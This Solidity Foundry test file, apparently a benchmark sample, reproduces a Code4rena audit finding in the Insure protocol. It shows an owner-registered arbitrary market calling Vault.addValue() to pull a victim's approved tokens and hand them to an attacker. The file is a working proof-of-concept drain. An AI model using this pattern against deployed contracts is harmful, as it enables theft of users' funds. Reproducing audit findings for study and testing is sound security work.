// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-01-insure__H7
// Bug: Registry.supportMarket() lets the registry owner (or factory) register an arbitrary address as a market, which can then call Vault.addValue() to pull approved user funds.
// Test: Owner registers an arbitrary address via supportMarket(), which pulls victim's approved tokens via Vault.addValue() and lets attacker withdraw them.
pragma solidity ^0.8.7;

import {Vm} from "forge-std/Vm.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {Registry, Vault} from "../../contracts/code4rena/2022-01-insure/H7_Vault/Registry.sol";

contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (msg.sender != from) {
            allowance[from][msg.sender] -= amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockOwnership {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }
}

contract VaultPocTest is StdAssertions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    MockToken token;
    MockOwnership ownership;
    Registry registry;
    Vault vault;

    address owner = address(0xA11CE);
    address arbitraryMarket = address(0xBEEF);
    address victim = address(0xCAFE);
    address attacker = address(0xBAD);

    function setUp() public {
        token = new MockToken();
        ownership = new MockOwnership(owner);
        registry = new Registry(address(ownership));
        vault = new Vault(
            address(token),
            address(registry),
            address(0),
            address(ownership)
        );

        token.mint(victim, 1000e18);
        vm.prank(victim);
        token.approve(address(vault), 1000e18);
    }

    function test_supportMarket_arbitraryMarketCanPullApprovedUserFunds() public {
        assertEq(registry.isListed(arbitraryMarket), false);
        assertEq(token.balanceOf(victim), 1000e18);
        assertEq(token.balanceOf(attacker), 0);

        vm.prank(owner);
        registry.supportMarket(arbitraryMarket);
        assertEq(registry.isListed(arbitraryMarket), true);

        vm.prank(arbitraryMarket);
        vault.addValue(1000e18, victim, attacker);

        vm.prank(attacker);
        vault.withdrawValue(1000e18, attacker);

        assertEq(token.balanceOf(victim), 0);
        assertEq(token.balanceOf(attacker), 1000e18);
    }
}
